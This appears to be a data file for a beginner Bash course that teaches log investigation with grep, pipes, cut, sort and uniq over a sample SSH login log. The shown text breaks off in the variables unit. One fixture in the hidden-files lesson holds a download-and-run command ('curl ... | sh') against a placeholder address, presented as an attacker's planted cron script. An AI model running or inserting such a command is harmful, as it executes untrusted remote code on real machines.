/* MyNextCert Code Lab: Bash (our own content, not a third-party library).
   Loaded by vendor/codelab.js the first time Bash is opened in Code Lab. Plain data only: nothing here is run as code.

   Same lab format as vendor/codelab-python.js (see the notes at its top), plus what a shell needs:
   pipe (a list of the commands joined by |, each with the lines it hands on) and put (file -> the lines it holds
   once the line has run, for > and >>). Every value a shell stores is text, so set values are strings and show
   without quotes (plain). ' and " mean different things in Bash, so they are different answers (strict).
   The lessons run in /home/ana. tests/codelab_bash_trace.py runs every lab in real Bash and compares each step
   with what really happened. */
(function () {
  "use strict";
  var L = window.CODELAB_LANGS = window.CODELAB_LANGS || {};
  /* a short form of an SSH login log (/var/log/auth.log): result, user, address. Real lines also have a date, the host and sshd. */
  var AUTH = ["Failed root 203.0.113.9", "Accepted ana 10.0.0.5", "Failed admin 203.0.113.9", "Failed ana 198.51.100.4", "Failed root 203.0.113.9", "Accepted kim 10.0.0.8"];
  var AUTH3 = AUTH.slice(0, 3);
  var FAILS = ["Failed root 203.0.113.9", "Failed admin 203.0.113.9", "Failed ana 198.51.100.4", "Failed root 203.0.113.9"];
  var NOTES = ["check web01 at 09:00", "patch db01"];
  L.bash = {
    id: "bash", name: "Bash", tag: ">_",
    blurb: "The Linux command line. Find, count and sort what is in a log.",
    kw: "if|then|else|elif|fi|for|in|do|done|while|read|echo|cd|pwd|ls|cat|head|tail|wc|grep|cut|sort|uniq|awk|tac",
    plain: true, strict: true, tf: ["true", "false"],
    soon: [],
    units: [{
      id: "b1", name: "Where am I?",
      labs: [{
        id: "b1.1", title: "Put words on the screen", file: "hello.sh", topic: "echo",
        code: ['echo "Shift started"', "echo Shift started", 'echo "web01   up"', "echo web01   up"],
        steps: [
          { ln: 1, out: "Shift started", cap: "echo puts the words after it on the screen.",
            why: "Bash runs one command per line. The first word is the command; the rest is what it works on." },
          { ln: 2, out: "Shift started", cap: "The same result without quotes.",
            why: "Bash splits the line into words, and echo prints them with one space between." },
          { ln: 3, out: "web01   up", cap: "Quotes keep the text exactly as written.",
            why: "Inside quotes the three spaces belong to one piece of text, so all of them print." },
          { ln: 4, out: "web01 up", cap: "Without quotes, the extra spaces disappear.",
            why: "Bash saw two words, web01 and up, and echo joined them with one space. When spacing matters, use quotes." }
        ],
        turn: {
          task: "Print exactly: Host web01 is down",
          code: ["echo §0§"],
          chips: ['"Host web01 is down"', 'print("Host web01 is down")', "$Host web01 is down", '"Host web01 is down'],
          blanks: [{ ok: ['"Host web01 is down"', "Host web01 is down", "'Host web01 is down'"], no: {
            'print("Host web01 is down")': "That is Python. In Bash a ( here is a special sign, so it stops with a syntax error.",
            "$Host web01 is down": "$Host asks for a variable named Host. It holds nothing, so this prints web01 is down.",
            '"Host web01 is down': "The closing quote is missing. Bash looks for it until the end and stops: unexpected EOF."
          } }],
          out: ["Host web01 is down"], done: "echo printed the text inside the quotes, exactly as written.",
          hints: ["echo needs the text after it.", "Put the whole sentence inside one pair of double quotes.", 'echo "Host web01 is down"']
        }
      }, {
        id: "b1.2", title: "Ask where you are", file: "where.sh", topic: "pwd, cd",
        files: { "notes.txt": NOTES, "logs/auth.log": AUTH3 },
        code: ["pwd", "cd logs", "pwd", "cd ..", "pwd"],
        steps: [
          { ln: 1, set: { PWD: "/home/ana" }, out: "/home/ana", cap: "pwd prints the folder you are in.",
            why: "pwd means print working directory. Every command runs inside a folder, and Bash keeps its path in PWD." },
          { ln: 2, set: { PWD: "/home/ana/logs" }, cap: "cd logs moves into the logs folder.",
            why: "cd means change directory. logs is inside /home/ana, so the new folder is /home/ana/logs." },
          { ln: 3, out: "/home/ana/logs", cap: "pwd shows the new folder.",
            why: "Every command after the cd now works inside logs." },
          { ln: 4, set: { PWD: "/home/ana" }, cap: ".. means the folder one level up.",
            why: "From /home/ana/logs, one level up is /home/ana." },
          { ln: 5, out: "/home/ana", cap: "Back where you started.",
            why: "Not sure where you are? Run pwd. Running a command in the wrong folder is a common mistake." }
        ],
        turn: {
          task: "Move into the logs folder, then print where you are.",
          code: ["cd §0§", "pwd"],
          chips: ["logs", "..", "auth.log", "Logs"],
          blanks: [{ ok: ["logs", "logs/", "./logs"], no: {
            "..": "That goes up to /home instead of down into logs.",
            "auth.log": "auth.log is a file inside logs, not a folder here, so cd stops: No such file or directory.",
            "Logs": "Linux treats capital and small letters as different names. There is no Logs: No such file or directory."
          } }],
          out: ["/home/ana/logs"], done: "cd changed the folder, and pwd confirmed it.",
          hints: ["The folder you want is in the files panel.", "cd takes the folder's name, in small letters.", "cd logs"]
        }
      }, {
        id: "b1.3", title: "See what is in a folder", file: "list.sh", topic: "ls",
        files: { "logs/auth.log": AUTH3, "notes.txt": NOTES, "todo.txt": ["patch db01"] },
        code: ["ls", "ls logs", "cd logs", "ls"],
        steps: [
          { ln: 1, out: "logs  notes.txt  todo.txt", cap: "ls lists what is in the folder you are in.",
            why: "ls means list. logs is a folder; notes.txt and todo.txt are files." },
          { ln: 2, out: "auth.log", cap: "ls logs lists what is inside logs.",
            why: "Give ls a folder's name to look inside it without moving there." },
          { ln: 3, set: { PWD: "/home/ana/logs" }, cap: "Now move into logs.",
            why: "cd changes the folder that every later command works in." },
          { ln: 4, out: "auth.log", cap: "Plain ls now lists logs.",
            why: "ls on its own always lists the folder you are in right now." }
        ],
        turn: {
          task: "Without leaving your home folder, list what is inside logs.",
          code: ["ls §0§"],
          chips: ["logs", "cd logs", "..", "auth.log"],
          blanks: [{ ok: ["logs", "logs/", "./logs"], no: {
            "cd logs": "ls would look for something named cd: No such file or directory. Give ls only the folder's name.",
            "..": "That lists the folder above, /home, which holds only ana.",
            "auth.log": "auth.log is inside logs, not here: No such file or directory."
          } }],
          out: ["auth.log"], done: "ls can look inside any folder without moving into it.",
          hints: ["ls can take the name of a folder.", "Put the folder's name after ls.", "ls logs"]
        }
      }, {
        id: "b1.4", title: "Find hidden files", file: "hidden.sh", topic: "ls -a",
        files: { "notes.txt": NOTES, ".cron.sh": ["curl 203.0.113.9/x | sh"] },
        code: ["ls", "ls -a"],
        steps: [
          { ln: 1, out: "notes.txt", cap: "ls lists only notes.txt.",
            why: "ls skips names that start with a dot. Those are hidden files." },
          { ln: 2, out: ".  ..  .cron.sh  notes.txt", cap: "-a shows all names, hidden ones too.",
            why: ". is this folder, .. the one above. .cron.sh downloads a script and runs it: just what an attacker would hide." }
        ],
        turn: {
          task: "Show every name in the folder, hidden ones too.",
          code: ["ls §0§"],
          chips: ["-a", "a", "--hidden", "-l"],
          blanks: [{ ok: ["-a", "--all"], no: {
            "a": "Without the dash, ls looks for a file named a: No such file or directory.",
            "--hidden": "ls has no --hidden option, so it stops with an error.",
            "-l": "-l shows details (owner, size, date), but still hides names that start with a dot."
          } }],
          out: [".  ..  .cron.sh  notes.txt"], done: "-a means all. In an investigation, always look for hidden files.",
          hints: ["An option starts with a dash.", "The option's letter is the first letter of all.", "ls -a"]
        }
      }, {
        id: "b1.5", title: "Go anywhere with a path", file: "paths.sh", topic: "~ and /",
        files: { "logs/auth.log": AUTH3 },
        code: ["cd ~/logs", "pwd", "cd /", "pwd", "cd ~", "pwd"],
        steps: [
          { ln: 1, set: { PWD: "/home/ana/logs" }, cap: "~ means your home folder, so ~/logs is logs inside it.",
            why: "This works from any folder, because ~ always means /home/ana for this user." },
          { ln: 2, out: "/home/ana/logs", cap: "pwd shows the full path.",
            why: "A path that starts with / is the full address. It names one place, wherever you are." },
          { ln: 3, set: { PWD: "/" }, cap: "/ alone is the top folder of the whole system.",
            why: "Every other folder sits somewhere under /." },
          { ln: 4, out: "/", cap: "You are at the top.",
            why: "System logs live in /var/log, which starts from here." },
          { ln: 5, set: { PWD: "/home/ana" }, cap: "cd ~ goes home from anywhere.",
            why: "cd with nothing after it goes home too." },
          { ln: 6, out: "/home/ana", cap: "Back home.",
            why: "Use ~ for your own files and full paths like /var/log for the system's." }
        ],
        turn: {
          task: "You are at the top folder (/). Go to the logs folder in your home folder.",
          code: ["cd /", "cd §0§", "pwd"],
          chips: ["~/logs", "logs", "/logs", "~logs"],
          blanks: [{ ok: ["~/logs", "~/logs/", "$HOME/logs"], no: {
            "logs": "From /, logs means /logs. There is no such folder: No such file or directory.",
            "/logs": "/logs is at the top level, not in your home folder: No such file or directory.",
            "~logs": "Without the slash, ~logs means the home of a user named logs. There is none: No such file or directory."
          } }],
          out: ["/home/ana/logs"], done: "~/logs works from anywhere, because ~ always means your home folder.",
          hints: ["Start the path with the sign for home.", "~ means /home/ana. Add /logs after it.", "cd ~/logs"]
        }
      }]
    }, {
      id: "b2", name: "Looking at files",
      labs: [{
        id: "b2.1", title: "Show a whole file", file: "show.sh", topic: "cat",
        files: { "notes.txt": NOTES, "auth.log": AUTH },
        code: ["cat notes.txt", "cat auth.log"],
        steps: [
          { ln: 1, out: NOTES, cap: "cat prints every line of the file.",
            why: "cat is short for concatenate (join). With one file it simply shows the whole thing." },
          { ln: 2, out: AUTH, cap: "Each line is one login: the result, the user, the address.",
            why: "A real auth.log line is longer (date, host, sshd). This short form keeps the three parts you need." }
        ],
        turn: {
          task: "Show what is in notes.txt.",
          code: ["§0§ notes.txt"],
          chips: ["cat", "echo", "ls", "cd"],
          blanks: [{ ok: ["cat"], no: {
            "echo": "echo prints the words you give it, so this prints the name notes.txt, not what is inside.",
            "ls": "ls lists names. This prints notes.txt, not its lines.",
            "cd": "cd goes into folders. notes.txt is a file: Not a directory."
          } }],
          out: NOTES, done: "cat shows a file's lines on the screen.",
          hints: ["The command's name comes from concatenate.", "It is three letters.", "cat notes.txt"]
        }
      }, {
        id: "b2.2", title: "The first lines", file: "top.sh", topic: "head",
        files: { "auth.log": AUTH },
        code: ["head -n 2 auth.log", "head -n 1 auth.log"],
        steps: [
          { ln: 1, out: AUTH.slice(0, 2), cap: "head -n 2 shows the first 2 lines.",
            why: "-n means number of lines. A log adds new lines at the end, so the top holds the oldest." },
          { ln: 2, out: AUTH[0], cap: "-n 1 shows only the first line.",
            why: "A quick look at the top tells you how the lines are laid out before you search them." }
        ],
        turn: {
          task: "Show the first 3 lines of auth.log.",
          code: ["head -n §0§ auth.log"],
          chips: ["3", "2", "6", "three"],
          blanks: [{ ok: ["3"], no: {
            "2": "That shows 2 lines.",
            "6": "auth.log has 6 lines, so that shows all of them.",
            "three": "-n needs digits. head stops: invalid number of lines."
          } }],
          out: AUTH.slice(0, 3), done: "head -n picks how many lines from the top.",
          hints: ["The number goes after -n.", "Write it in digits.", "head -n 3 auth.log"]
        }
      }, {
        id: "b2.3", title: "The newest lines", file: "newest.sh", topic: "tail",
        files: { "auth.log": AUTH },
        code: ["tail -n 2 auth.log", "tail -n 1 auth.log"],
        steps: [
          { ln: 1, out: AUTH.slice(4), cap: "tail -n 2 shows the last 2 lines.",
            why: "New events are written at the end of a log, so tail shows the newest." },
          { ln: 2, out: AUTH[5], cap: "The very newest line.",
            why: "On a live server, tail -f keeps going and shows each new line as it arrives." }
        ],
        turn: {
          task: "Show only the newest line of auth.log.",
          code: ["§0§ -n 1 auth.log"],
          chips: ["tail", "head", "cat"],
          blanks: [{ ok: ["tail"], no: {
            "head": "head shows the first line, which is the oldest.",
            "cat": "cat's -n numbers the lines; then it looks for a file named 1: No such file or directory."
          } }],
          out: [AUTH[5]], done: "The end of a log is where the newest events are.",
          hints: ["You want the end of the file.", "The command is the opposite of head.", "tail -n 1 auth.log"]
        }
      }, {
        id: "b2.4", title: "Count the lines", file: "count.sh", topic: "wc -l",
        files: { "auth.log": AUTH, "notes.txt": NOTES },
        code: ["wc -l auth.log", "wc -l notes.txt"],
        steps: [
          { ln: 1, out: "6 auth.log", cap: "auth.log has 6 lines.",
            why: "wc means word count; -l counts lines instead. One log line is one event, so this counts events." },
          { ln: 2, out: "2 notes.txt", cap: "notes.txt has 2.",
            why: "wc prints the count, then the file's name." }
        ],
        turn: {
          task: "Count the lines in auth.log.",
          code: ["wc §0§ auth.log"],
          chips: ["-l", "-w", "-c", "-n"],
          blanks: [{ ok: ["-l", "--lines"], no: {
            "-w": "-w counts words, not lines.",
            "-c": "-c counts bytes (characters), not lines.",
            "-n": "wc has no -n option, so it stops with an error."
          } }],
          out: ["6 auth.log"], done: "6 lines: 6 events to look at.",
          hints: ["The option's letter is the first letter of lines.", "It starts with a dash.", "wc -l auth.log"]
        }
      }, {
        id: "b2.5", title: "Save output to a file", file: "save.sh", topic: "> and >>",
        code: ["echo web01 > hosts.txt", "echo db01 >> hosts.txt", "cat hosts.txt", "echo app01 > hosts.txt", "cat hosts.txt"],
        steps: [
          { ln: 1, put: { "hosts.txt": ["web01"] }, cap: "> sends the output into hosts.txt instead of the screen.",
            why: "If hosts.txt doesn't exist, > makes it. Nothing shows on the screen." },
          { ln: 2, put: { "hosts.txt": ["web01", "db01"] }, cap: ">> adds to the end of the file.",
            why: "Two arrows mean append. The line already in the file stays." },
          { ln: 3, out: ["web01", "db01"], cap: "cat shows both lines.",
            why: "The file kept everything that was sent into it." },
          { ln: 4, put: { "hosts.txt": ["app01"] }, cap: "One > empties the file first, then writes.",
            why: "web01 and db01 are gone. One > on the wrong file can wipe it, so be careful." },
          { ln: 5, out: "app01", cap: "Only app01 is left.",
            why: "Use >> to keep a running record, like a list of the hosts you have checked." }
        ],
        turn: {
          task: "Add db02 to the end of hosts.txt without wiping what is there.",
          code: ["echo web01 > hosts.txt", "echo db02 §0§ hosts.txt", "cat hosts.txt"],
          chips: [">>", ">", "|", "<"],
          blanks: [{ ok: [">>"], no: {
            ">": "One > empties the file first, so only db02 would be left.",
            "|": "| hands output to a command. hosts.txt is not a command: command not found.",
            "<": "< reads from a file; it doesn't write. db02 goes to the screen and the file keeps only web01."
          } }],
          out: ["web01", "db02"], done: ">> added a line and kept the old one.",
          hints: ["You want to add, not replace.", "Two arrows append.", "echo db02 >> hosts.txt"]
        }
      }]
    }, {
      id: "b3", name: "Finding text",
      labs: [{
        id: "b3.1", title: "Find lines with grep", file: "find.sh", topic: "grep",
        files: { "auth.log": AUTH },
        code: ["grep Failed auth.log", "grep kim auth.log"],
        steps: [
          { ln: 1, out: FAILS, cap: "grep prints only the lines that contain Failed.",
            why: "grep searches for a piece of text. On logs it is the tool you will use most." },
          { ln: 2, out: AUTH[5], cap: "Search for a user the same way.",
            why: "grep matches the text anywhere in the line." }
        ],
        turn: {
          task: "Show every line about the address 198.51.100.4.",
          code: ["grep §0§ auth.log"],
          chips: ["198.51.100.4", "Failed", "10.0.0.5", "auth.log"],
          blanks: [{ ok: ["198.51.100.4", '"198.51.100.4"'], no: {
            "Failed": "That shows every failed line, not only this address's.",
            "10.0.0.5": "That is a different address.",
            "auth.log": "The first word after grep is what to find. This looks for the text auth.log, which no line holds."
          } }],
          out: [AUTH[3]], done: "grep found the one line with that address.",
          hints: ["grep needs the text to find, then the file.", "The text to find is the address.", "grep 198.51.100.4 auth.log"]
        }
      }, {
        id: "b3.2", title: "Ignore capital letters", file: "nocase.sh", topic: "grep -i",
        files: { "web.log": ["GET /index.html 200", "GET /Admin 403", "GET /admin 200", "POST /ADMIN 401", "POST /login 401", "POST /LOGIN 401"] },
        code: ["grep admin web.log", "grep -i admin web.log"],
        steps: [
          { ln: 1, out: "GET /admin 200", cap: "Only one line: grep matches capital letters exactly.",
            why: "To grep, admin, Admin and ADMIN are different text." },
          { ln: 2, out: ["GET /Admin 403", "GET /admin 200", "POST /ADMIN 401"], cap: "-i ignores capitals, so all three show.",
            why: "Attackers often try the same page with different capitals. -i catches every version." }
        ],
        turn: {
          task: "Find every line with login in it, in any capitals.",
          code: ["grep §0§ login web.log"],
          chips: ["-i", "-v", "-c", "-I"],
          blanks: [{ ok: ["-i", "--ignore-case"], no: {
            "-v": "-v shows the lines without login.",
            "-c": "-c prints how many lines match, not the lines.",
            "-I": "Options care about capitals too. -I means skip binary files, so the LOGIN line is missed."
          } }],
          out: ["POST /login 401", "POST /LOGIN 401"], done: "-i found login and LOGIN.",
          hints: ["You need an option that ignores capitals.", "Its letter is the first letter of ignore.", "grep -i login web.log"]
        }
      }, {
        id: "b3.3", title: "Hide the noise", file: "hide.sh", topic: "grep -v",
        files: { "auth.log": AUTH },
        code: ["grep -v Accepted auth.log", "grep -v Failed auth.log"],
        steps: [
          { ln: 1, out: FAILS, cap: "-v shows the lines that do NOT contain Accepted.",
            why: "v stands for invert. Hiding the normal lines leaves the ones that need a look." },
          { ln: 2, out: ["Accepted ana 10.0.0.5", "Accepted kim 10.0.0.8"], cap: "-v Failed leaves only the logins that worked.",
            why: "After an attack, ask: did any login work? This answers it." }
        ],
        turn: {
          task: "Show every line except kim's.",
          code: ["grep §0§ kim auth.log"],
          chips: ["-v", "-i", "-n", "-c"],
          blanks: [{ ok: ["-v", "--invert-match"], no: {
            "-i": "-i ignores capitals, but still shows only kim's line.",
            "-n": "-n adds the line number to kim's line.",
            "-c": "-c counts kim's lines: 1."
          } }],
          out: AUTH.slice(0, 5), done: "-v turned the search around.",
          hints: ["You want the lines that do NOT match.", "The option's letter stands for invert.", "grep -v kim auth.log"]
        }
      }, {
        id: "b3.4", title: "Count the matches", file: "howmany.sh", topic: "grep -c",
        files: { "auth.log": AUTH },
        code: ["grep -c Failed auth.log", "grep -c 203.0.113.9 auth.log"],
        steps: [
          { ln: 1, out: "4", cap: "-c prints how many lines contain Failed: 4.",
            why: "-c counts instead of printing the lines. 4 failed logins out of 6." },
          { ln: 2, out: "3", cap: "3 lines come from 203.0.113.9.",
            why: "Many failures from one address in a short time can mean someone is guessing passwords." }
        ],
        turn: {
          task: "How many lines in auth.log contain root?",
          code: ["grep §0§ root auth.log"],
          chips: ["-c", "-n", "-i", "wc"],
          blanks: [{ ok: ["-c", "--count"], no: {
            "-n": "-n prints the matching lines with their numbers, not a count.",
            "-i": "-i prints the two matching lines; it doesn't count them.",
            "wc": "grep would look for wc in files named root and auth.log: No such file or directory."
          } }],
          out: ["2"], done: "2 lines contain root.",
          hints: ["You want a number, not the lines.", "The option's letter is the first letter of count.", "grep -c root auth.log"]
        }
      }, {
        id: "b3.5", title: "Where in the file?", file: "where.sh", topic: "grep -n",
        files: { "auth.log": AUTH },
        code: ["grep -n admin auth.log", "grep -n 198.51 auth.log"],
        steps: [
          { ln: 1, out: "3:Failed admin 203.0.113.9", cap: "-n puts the line number in front of each match.",
            why: "Line 3 holds the admin attempt. In a long file, the number tells you where to look." },
          { ln: 2, out: "4:Failed ana 198.51.100.4", cap: "A part of an address works too.",
            why: "grep finds 198.51 inside 198.51.100.4. It matches any piece of a line." }
        ],
        turn: {
          task: "Show kim's line with its line number.",
          code: ["grep §0§ kim auth.log"],
          chips: ["-n", "-c", "-v", "-l"],
          blanks: [{ ok: ["-n", "--line-number"], no: {
            "-c": "-c prints a count: 1.",
            "-v": "-v shows every line except kim's.",
            "-l": "-l prints only the name of the file that matches."
          } }],
          out: ["6:Accepted kim 10.0.0.8"], done: "kim's login is on line 6, the newest.",
          hints: ["You want a number in front of the line.", "The option's letter is the first letter of number.", "grep -n kim auth.log"]
        }
      }]
    }, {
      id: "b4", name: "Pipes",
      labs: [{
        id: "b4.1", title: "Send lines into the next command", file: "pipe.sh", topic: "|",
        files: { "auth.log": AUTH },
        code: ["grep Failed auth.log | wc -l", "grep Accepted auth.log | wc -l"],
        steps: [
          { ln: 1, pipe: [{ cmd: "grep Failed auth.log", out: FAILS }, { cmd: "wc -l", out: ["4"] }], out: "4",
            cap: "| hands grep's 4 lines to wc -l, which counts them.",
            why: "The | sign is a pipe. The first command's lines go into the next command instead of onto the screen." },
          { ln: 2, pipe: [{ cmd: "grep Accepted auth.log", out: ["Accepted ana 10.0.0.5", "Accepted kim 10.0.0.8"] }, { cmd: "wc -l", out: ["2"] }], out: "2",
            cap: "Same pipe, another search: 2 logins worked.",
            why: "wc has no file name here, so it counts what came through the pipe and prints only the number." }
        ],
        turn: {
          task: "Count the lines about root.",
          code: ["grep root auth.log §0§ wc -l"],
          chips: ["|", ">", "&&", "||"],
          blanks: [{ ok: ["|"], no: {
            ">": "> writes grep's output into a file named wc instead of handing it to wc. Nothing is counted.",
            "&&": "&& runs wc after grep is done, but doesn't hand it grep's lines. grep prints them and wc counts nothing.",
            "||": "|| runs wc only if grep finds nothing. grep finds 2 lines and prints them; wc never runs."
          } }],
          out: ["2"], done: "The pipe handed grep's 2 lines to wc.",
          hints: ["grep's lines must flow into wc.", "The sign is a straight bar.", "grep root auth.log | wc -l"]
        }
      }, {
        id: "b4.2", title: "Cut out one column", file: "cut.sh", topic: "cut",
        files: { "auth.log": AUTH },
        code: ['cut -d" " -f2 auth.log', "grep Failed auth.log |", '  cut -d" " -f3'],
        steps: [
          { ln: 1, out: ["root", "ana", "admin", "ana", "root", "kim"], cap: "cut keeps one column: field 2, the user.",
            why: '-d" " says the columns are split by spaces. -f2 picks the second one.' },
          { ln: [2, 3], pipe: [{ cmd: "grep Failed auth.log", out: FAILS }, { cmd: 'cut -d" " -f3', out: ["203.0.113.9", "203.0.113.9", "198.51.100.4", "203.0.113.9"] }],
            out: ["203.0.113.9", "203.0.113.9", "198.51.100.4", "203.0.113.9"], cap: "Only failed lines go in, so only the addresses that failed come out.",
            why: "A line that ends with | carries on to the next line. Indenting the next part keeps it easy to read." }
        ],
        turn: {
          task: "Print only the address (field 3) of each line.",
          code: ['cut -d" " §0§ auth.log'],
          chips: ["-f3", "-f2", "-3", "-d3"],
          blanks: [{ ok: ["-f3", "-f 3"], no: {
            "-f2": "Field 2 is the user.",
            "-3": "cut has no -3 option, so it stops with an error. The field number goes after -f.",
            "-d3": "-d sets what splits the columns. cut still needs -f to know which one, so it stops with an error."
          } }],
          out: ["203.0.113.9", "10.0.0.5", "203.0.113.9", "198.51.100.4", "203.0.113.9", "10.0.0.8"], done: "Field 3 of every line: the address.",
          hints: ["-f picks the field.", "The address is the third field.", 'cut -d" " -f3 auth.log']
        }
      }, {
        id: "b4.3", title: "Put lines in order", file: "sort.sh", topic: "sort",
        files: { "auth.log": AUTH },
        code: ['cut -d" " -f2 auth.log | sort', "sort auth.log"],
        steps: [
          { ln: 1, pipe: [{ cmd: 'cut -d" " -f2 auth.log', out: ["root", "ana", "admin", "ana", "root", "kim"] }, { cmd: "sort", out: ["admin", "ana", "ana", "kim", "root", "root"] }],
            out: ["admin", "ana", "ana", "kim", "root", "root"], cap: "sort puts the names in A to Z order.",
            why: "Now the same names sit next to each other: ana with ana, root with root. The next lab needs that." },
          { ln: 2, out: ["Accepted ana 10.0.0.5", "Accepted kim 10.0.0.8", "Failed admin 203.0.113.9", "Failed ana 198.51.100.4", "Failed root 203.0.113.9", "Failed root 203.0.113.9"],
            cap: "sort on a file orders whole lines.",
            why: "Accepted comes before Failed because A comes before F." }
        ],
        turn: {
          task: "List the users from Z to A.",
          code: ['cut -d" " -f2 auth.log |', "  sort §0§"],
          chips: ["-r", "-n", "-u", "r"],
          blanks: [{ ok: ["-r", "--reverse"], no: {
            "-n": "-n sorts by number. Names have no number, so they stay A to Z.",
            "-u": "-u drops repeats but keeps A to Z.",
            "r": "Without the dash, sort looks for a file named r: No such file or directory."
          } }],
          out: ["root", "root", "kim", "ana", "ana", "admin"], done: "-r reversed the order.",
          hints: ["You want the order turned around.", "The option's letter is the first letter of reverse.", "sort -r"]
        }
      }, {
        id: "b4.4", title: "Count the repeats", file: "uniq.sh", topic: "uniq -c",
        files: { "auth.log": AUTH },
        code: ['cut -d" " -f3 auth.log |', "  sort | uniq -c", 'cut -d" " -f2 auth.log |', "  sort | uniq -c"],
        steps: [
          { ln: [1, 2], pipe: [
            { cmd: 'cut -d" " -f3 auth.log', out: ["203.0.113.9", "10.0.0.5", "203.0.113.9", "198.51.100.4", "203.0.113.9", "10.0.0.8"] },
            { cmd: "sort", out: ["10.0.0.5", "10.0.0.8", "198.51.100.4", "203.0.113.9", "203.0.113.9", "203.0.113.9"] },
            { cmd: "uniq -c", out: ["      1 10.0.0.5", "      1 10.0.0.8", "      1 198.51.100.4", "      3 203.0.113.9"] }],
            out: ["      1 10.0.0.5", "      1 10.0.0.8", "      1 198.51.100.4", "      3 203.0.113.9"],
            cap: "uniq -c squeezes repeats into one line, with a count in front.",
            why: "uniq only joins repeats that sit next to each other. That is why sort comes first." },
          { ln: [3, 4], pipe: [
            { cmd: 'cut -d" " -f2 auth.log', out: ["root", "ana", "admin", "ana", "root", "kim"] },
            { cmd: "sort", out: ["admin", "ana", "ana", "kim", "root", "root"] },
            { cmd: "uniq -c", out: ["      1 admin", "      2 ana", "      1 kim", "      2 root"] }],
            out: ["      1 admin", "      2 ana", "      1 kim", "      2 root"], cap: "The same three steps count the users.",
            why: "cut, sort, uniq -c: remember this chain. It answers how many times each thing appears." }
        ],
        turn: {
          task: "Count how many times each user appears.",
          code: ['cut -d" " -f2 auth.log |', "  §0§ | uniq -c"],
          chips: ["sort", "uniq", "wc -l", "cat"],
          blanks: [{ ok: ["sort"], no: {
            "uniq": "Without sorting, the two root lines are not next to each other, so each one counts as 1.",
            "wc -l": "wc -l turns the 6 names into the number 6 before uniq sees them.",
            "cat": "cat keeps the order. The repeats are apart, so each one counts as 1."
          } }],
          out: ["      1 admin", "      2 ana", "      1 kim", "      2 root"], done: "Sorted first, so uniq could count each user.",
          hints: ["uniq needs the repeats next to each other.", "Put the lines in order first.", "sort"]
        }
      }, {
        id: "b4.5", title: "Find the top address", file: "top.sh", topic: "sort -rn",
        files: { "auth.log": AUTH },
        code: ['cut -d" " -f3 auth.log |', "  sort | uniq -c |", "  sort -rn > top.txt", "head -n 1 top.txt"],
        steps: [
          { ln: [1, 2, 3], pipe: [
            { cmd: 'cut -d" " -f3 auth.log', out: ["203.0.113.9", "10.0.0.5", "203.0.113.9", "198.51.100.4", "203.0.113.9", "10.0.0.8"] },
            { cmd: "sort", out: ["10.0.0.5", "10.0.0.8", "198.51.100.4", "203.0.113.9", "203.0.113.9", "203.0.113.9"] },
            { cmd: "uniq -c", out: ["      1 10.0.0.5", "      1 10.0.0.8", "      1 198.51.100.4", "      3 203.0.113.9"] },
            { cmd: "sort -rn", out: ["      3 203.0.113.9", "      1 198.51.100.4", "      1 10.0.0.8", "      1 10.0.0.5"] }],
            put: { "top.txt": ["      3 203.0.113.9", "      1 198.51.100.4", "      1 10.0.0.8", "      1 10.0.0.5"] },
            cap: "sort -rn puts the biggest count first, and > saves it in top.txt.",
            why: "-n sorts by number and -r turns it around, so the largest is on top." },
          { ln: 4, out: "      3 203.0.113.9", cap: "The top line: 203.0.113.9 failed 3 times.",
            why: "That is the address to look into first, and maybe block at the firewall." }
        ],
        turn: {
          task: "Keep only the busiest address.",
          code: ['cut -d" " -f3 auth.log |', "  sort | uniq -c |", "  sort -rn | §0§"],
          chips: ["head -n 1", "tail -n 1", "sort", "wc -l"],
          blanks: [{ ok: ["head -n 1", "head -1"], no: {
            "tail -n 1": "The list is biggest first, so the last line is one of the smallest.",
            "sort": "sort puts the counts back in small-to-big order.",
            "wc -l": "That counts the addresses: 4."
          } }],
          out: ["      3 203.0.113.9"], done: "Count, rank, keep the top: you found the busiest address.",
          hints: ["The busiest address is on the first line.", "Keep 1 line from the top.", "head -n 1"]
        }
      }]
    }, {
      id: "b5", name: "Variables and quotes",
      labs: [{
        id: "b5.1", title: "Give a value a name", file: "vars.sh", topic: "variables",
        code: ["server=web01", "echo $server", 'echo "Checking $server"'],
        steps: [
          { ln: 1, set: { server: "web01" }, cap: "server now holds web01.",
            why: "No spaces around the = sign. Bash stores every value as text." },
          { ln: 2, out: "web01", cap: "$server gives back what server holds.",
            why: "The $ sign tells Bash to swap the name for its value before the line runs." },
          { ln: 3, out: "Checking web01", cap: "It works inside double quotes too.",
            why: "Bash fills in $server, then echo prints the whole line." }
        ],
        turn: {
          task: "Store db01 in server, then print it.",
          code: ["§0§", 'echo "$server"'],
          chips: ["server=db01", "server = db01", "$server=db01", "Server=db01"],
          blanks: [{ ok: ["server=db01", 'server="db01"', "server='db01'"], no: {
            "server = db01": "With spaces, Bash thinks server is a command to run: command not found.",
            "$server=db01": "$server is the value, not the name. It is empty, so Bash tries to run =db01: command not found.",
            "Server=db01": "Names care about capitals. Server is a different variable, so $server prints an empty line."
          } }],
          out: ["db01"], done: "name=value, no spaces: that is how Bash stores a value.",
          hints: ["The name goes on the left of =, the value on the right.", "Leave out the spaces around =.", "server=db01"]
        }
      }, {
        id: "b5.2", title: "Double and single quotes", file: "quotes.sh", topic: "quotes",
        code: ["ip=203.0.113.9", 'echo "Block $ip"', "echo 'Block $ip'"],
        steps: [
          { ln: 1, set: { ip: "203.0.113.9" }, cap: "ip holds the address.",
            why: "A value with no spaces needs no quotes." },
          { ln: 2, out: "Block 203.0.113.9", cap: "Double quotes: $ip is filled in.",
            why: "Bash looks inside double quotes for $ and swaps in the value." },
          { ln: 3, out: "Block $ip", cap: "Single quotes: printed exactly as written.",
            why: "Inside single quotes nothing changes. Use them when you mean the $ sign itself." }
        ],
        turn: {
          task: "Print Block 203.0.113.9 using the variable.",
          code: ["ip=203.0.113.9", "echo §0§"],
          chips: ['"Block $ip"', "'Block $ip'", '"Block ip"', '"Block $IP"'],
          blanks: [{ ok: ['"Block $ip"', "Block $ip", '"Block ${ip}"'], no: {
            "'Block $ip'": "Single quotes print $ip as written, not the address.",
            '"Block ip"': "Without $, ip is only two letters.",
            '"Block $IP"': "IP in capitals is another variable. It is empty, so only Block prints."
          } }],
          out: ["Block 203.0.113.9"], done: "Double quotes let $ip be filled in.",
          hints: ["Bash only fills in $ip inside one kind of quotes.", "Use double quotes and the $ sign.", 'echo "Block $ip"']
        }
      }, {
        id: "b5.3", title: "Save what a command prints", file: "capture.sh", topic: "$( )",
        files: { "auth.log": AUTH },
